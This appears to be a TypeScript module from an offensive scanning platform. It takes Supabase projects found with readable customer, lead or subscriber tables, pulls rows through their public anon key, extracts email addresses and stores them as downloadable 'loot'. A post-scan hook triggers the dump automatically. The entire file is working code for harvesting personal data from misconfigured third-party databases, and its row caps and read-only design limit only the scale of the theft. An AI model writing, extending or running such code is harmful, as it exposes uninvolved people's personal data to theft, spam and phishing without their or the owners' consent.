/**
 * BaaS email dump — bounded extraction of anon-readable Supabase tables.
 *
 * When a scan discovers a Supabase project whose public anon key can read a
 * customer-like table (leads/customers/subscribers/...), this module pulls a
 * bounded slice of rows through PostgREST, extracts email-shaped values, and
 * saves the result as standard loot: per-table CSV + a consolidated emails.csv
 * + manifest, in the same dump-directory layout the Loot download endpoint
 * serves. Read-only, paginated, wall-clocked, and deduplicated per project.
 */

import { mkdir, writeFile } from "node:fs/promises";
import path from "node:path";
import { prisma } from "../db";
import { dumpDirectory, assertDumpDiskAvailable, scoreTableName } from "../exploits/db-dump";

const PAGE_SIZE = 100;
const MAX_ROWS_PER_TABLE = 500;
const MAX_TABLES = 3;
const WALL_MS = 60_000;
const MAX_BYTES = 8 * 1024 * 1024;

const EMAIL_RE = /[A-Za-z0-9._%+-]+@[A-Za-z0-9-]+(?:\.[A-Za-z0-9-]+)+/g;

export type BaasDumpInput = {
  userId: string;
  scanId?: string;
  runId?: string;
  findingId?: string;
  /** Human label for the loot row (site or project). */
  target: string;
  /** Supabase project base, e.g. https://ref.supabase.co */
  baseUrl: string;
  anonKey: string;
  /** Candidate table names, best-first (already ranked by the caller). */
  tables: string[];
  maxRowsPerTable?: number;
  maxTables?: number;
};

function csvCell(value: unknown): string {
  const s = typeof value === "string" ? value : value === null || value === undefined ? "" : JSON.stringify(value);
  return /[",\n\r]/.test(s) ? `"${s.replace(/"/g, '""')}"` : s;
}

/** Flatten one level: nested objects/arrays become compact JSON strings. */
function rowToCells(row: Record<string, unknown>): { columns: string[]; cells: string[] } {
  const columns = Object.keys(row).slice(0, 60);
  const cells = columns.map((c) => csvCell(row[c]));
  return { columns, cells };
}

function extractEmails(row: Record<string, unknown>): string[] {
  const out = new Set<string>();
  for (const [key, value] of Object.entries(row)) {
    if (typeof value !== "string") continue;
    for (const m of value.matchAll(EMAIL_RE)) {
      if (out.size >= 200) break;
      out.add(m[0].toLowerCase());
    }
    void key;
  }
  return [...out];
}

/** Fetch one page of rows through PostgREST with the public anon role. */
async function fetchRows(
  base: string,
  table: string,
  anonKey: string,
  offset: number,
  signal: AbortSignal
): Promise<{ rows: Record<string, unknown>[]; total: number | null }> {
  const url = `${base.replace(/\/$/, "")}/rest/v1/${encodeURIComponent(table)}?select=*&limit=${PAGE_SIZE}&offset=${offset}`;
  const res = await fetch(url, {
    signal,
    headers: {
      apikey: anonKey,
      Authorization: `Bearer ${anonKey}`,
      Accept: "application/json",
      "Prefer": "count=exact",
    },
  });
  if (!res.ok) throw new Error(`HTTP ${res.status} on ${table} offset ${offset}`);
  const body = (await res.text().catch(() => "")).slice(0, 2_000_000);
  const rows: unknown = JSON.parse(body);
  if (!Array.isArray(rows)) throw new Error(`Unexpected body for ${table}`);
  const range = res.headers.get("content-range") ?? "";
  const totalStr = range.split("/")[1] ?? "";
  const total = /^\d+$/.test(totalStr) ? Number(totalStr) : null;
  return { rows: rows as Record<string, unknown>[], total };
}

/**
 * Run the bounded dump. Creates the SqlDump row, writes loot files, finalizes
 * the row. Never throws on network errors — the row records the outcome.
 */
export async function dumpSupabaseEmails(input: BaasDumpInput): Promise<{ dumpId: string; emails: number; rows: number; tables: string[] }> {
  const maxTables = Math.max(1, Math.min(input.maxTables ?? MAX_TABLES, MAX_TABLES));
  const maxRows = Math.max(1, Math.min(input.maxRowsPerTable ?? MAX_ROWS_PER_TABLE, MAX_ROWS_PER_TABLE));
  const ranked = [...input.tables]
    .sort((a, b) => scoreTableName(b) - scoreTableName(a) || a.localeCompare(b))
    .slice(0, maxTables);

  await assertDumpDiskAvailable();
  const row = await prisma.sqlDump.create({
    data: {
      userId: input.userId,
      scanId: input.scanId ?? null,
      findingId: input.findingId ?? null,
      runId: input.runId ?? null,
      target: input.target.slice(0, 400),
      kind: "SUPABASE",
      profile: "CREDENTIALS_ONLY",
      database: ranked[0] ?? "?",
      status: "RUNNING",
      tablesJson: "[]",
    },
    select: { id: true },
  });
  const id = row.id;
  const dir = path.join(dumpDirectory(), id);
  await mkdir(dir, { recursive: true });

  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(new Error("Dump wall-clock exceeded.")), WALL_MS);
  const tableSummaries: Array<{ table: string; rows: number; emails: number; bytes: number }> = [];
  const allEmails = new Set<string>();
  let totalRows = 0;
  let bytes = 0;
  let truncatedReason: string | null = null;

  try {
    for (const table of ranked) {
      if (tableSummaries.length >= maxTables) break;
      const allRows: Record<string, unknown>[] = [];
      for (let offset = 0; offset < maxRows; offset += PAGE_SIZE) {
        const { rows, total } = await fetchRows(input.baseUrl, table, input.anonKey, offset, controller.signal);
        allRows.push(...rows);
        if (rows.length < PAGE_SIZE || (total !== null && offset + rows.length >= total)) break;
      }
      if (!allRows.length) continue;
      const sliced = allRows.slice(0, maxRows);
      totalRows += sliced.length;

      // Per-table CSV.
      const columnSet = new Set<string>();
      for (const r of sliced) for (const c of Object.keys(r).slice(0, 60)) columnSet.add(c);
      const columns = [...columnSet].slice(0, 60);
      const lines = [columns.map(csvCell).join(",")];
      const tableEmails = new Set<string>();
      for (const r of sliced) {
        const { cells } = rowToCells(Object.fromEntries(columns.map((c) => [c, r[c] ?? null])));
        lines.push(cells.join(","));
        for (const email of extractEmails(r)) tableEmails.add(email);
      }
      for (const e of tableEmails) allEmails.add(e);
      const csv = lines.join("\r\n") + "\r\n";
      await writeFile(path.join(dir, `${table.replace(/[^A-Za-z0-9_-]/g, "_")}.csv`), csv, "utf8");
      bytes += Buffer.byteLength(csv);
      tableSummaries.push({ table, rows: sliced.length, emails: tableEmails.size, bytes: Buffer.byteLength(csv) });
      if (allRows.length > maxRows) truncatedReason = truncatedReason ?? `Row cap (${maxRows}) reached`;
      if (bytes > MAX_BYTES) {
        truncatedReason = truncatedReason ?? "Byte budget reached";
        break;
      }
    }

    // Consolidated email list.
    if (allEmails.size) {
      const emailCsv = ["email", ...[...allEmails]].join("\r\n") + "\r\n";
      await writeFile(path.join(dir, "emails.csv"), emailCsv, "utf8");
      bytes += Buffer.byteLength(emailCsv);
    }

    const manifest = {
      kind: "SUPABASE",
      target: input.target,
      project: input.baseUrl,
      anonKeyRedacted: `${input.anonKey.slice(0, 8)}…${input.anonKey.slice(-4)}`,
      tables: tableSummaries,
      totalRows,
      uniqueEmails: allEmails.size,
      readAt: new Date().toISOString(),
      note: "Read-only paginated reads through the target's public anon key. No writes, no service-role key, no auth-user enumeration.",
    };
    await writeFile(path.join(dir, "manifest.json"), JSON.stringify(manifest, null, 2), "utf8");

    await prisma.sqlDump.update({
      where: { id },
      data: {
        status: truncatedReason ? "PARTIAL" : "DONE",
        database: tableSummaries[0]?.table ?? "?",
        tablesJson: JSON.stringify(tableSummaries),
        totalTables: tableSummaries.length,
        totalRows,
        credentialRows: allEmails.size,
        bytes,
        truncatedReason,
        finishedAt: new Date(),
      },
    });
    console.log(`[baas-dump] ${id}: ${tableSummaries.length} table(s), ${totalRows} rows, ${allEmails.size} emails from ${input.baseUrl}`);
    return { dumpId: id, emails: allEmails.size, rows: totalRows, tables: tableSummaries.map((t) => t.table) };
  } catch (error) {
    const message = (error as Error).message.slice(0, 500);
    await prisma.sqlDump
      .update({
        where: { id },
        data: { status: "ERROR", error: message, tablesJson: JSON.stringify(tableSummaries), totalTables: tableSummaries.length, totalRows, credentialRows: allEmails.size, bytes, finishedAt: new Date() },
      })
      .catch(() => null);
    console.error(`[baas-dump] ${id} failed:`, message);
    return { dumpId: id, emails: allEmails.size, rows: totalRows, tables: tableSummaries.map((t) => t.table) };
  } finally {
    clearTimeout(timer);
  }
}

/** True when this project already has a dump for the user (dedupe). */
export async function hasBaasDumpFor(userId: string, baseUrl: string): Promise<boolean> {
  const host = baseUrl.replace(/\/$/, "").replace(/^https?:\/\//, "").toLowerCase();
  const existing = await prisma.sqlDump.findFirst({
    where: { userId, kind: "SUPABASE", target: { contains: host } },
    select: { id: true },
  });
  return Boolean(existing);
}

/**
 * Post-scan hook: parse the enriched "Cloud Database" finding produced by the
 * BaaS probe, and — only when a customer/lead-shaped table is anon-readable —
 * run the bounded email dump into loot. Called fire-and-forget by scan-service
 * after findings are persisted; must never throw.
 */
export async function dumpSupabaseEmailsFromFindings(
  scanId: string,
  findings: Array<{ title: string; category: string; evidence?: string | null }>
): Promise<void> {
  const finding = findings.find(
    (f) => f.category === "Cloud Database" && /Supabase/i.test(f.title) && /supabase\.co/i.test(f.evidence ?? "")
  );
  if (!finding?.evidence) return;
  const baseMatch = finding.evidence.match(/https:\/\/[a-z0-9-]+\.supabase\.co/i);
  const keyMatch = finding.evidence.match(/Anon key: (\S+)/);
  const tablesMatch = finding.evidence.match(/Readable tables: ([^\n]+)/);
  if (!baseMatch || !keyMatch) return;
  const baseUrl = baseMatch[0].toLowerCase();
  const anonKey = keyMatch[1]!;
  const tables = tablesMatch
    ? tablesMatch[1]!
        .split(",")
        .map((s) => s.trim().replace(/\(\d+ cols?\)$/, "").trim())
        .filter((t) => /^[A-Za-z_][A-Za-z0-9_]*$/.test(t))
    : [];
  // Gate: only dump when at least one customer/lead-shaped table is readable.
  const customerLike = tables.filter((t) => scoreTableName(t) > 0);
  if (!customerLike.length) return;

  const scan = await prisma.scan.findUnique({
    where: { id: scanId },
    select: { target: { select: { userId: true, name: true, reference: true } } },
  });
  if (!scan) return;
  if (await hasBaasDumpFor(scan.target.userId, baseUrl)) return;

  const host = baseUrl.replace(/^https?:\/\//, "");
  await dumpSupabaseEmails({
    userId: scan.target.userId,
    scanId,
    target: `${scan.target.name || scan.target.reference || host} (${host})`.slice(0, 400),
    baseUrl,
    anonKey,
    tables: customerLike,
  });
}
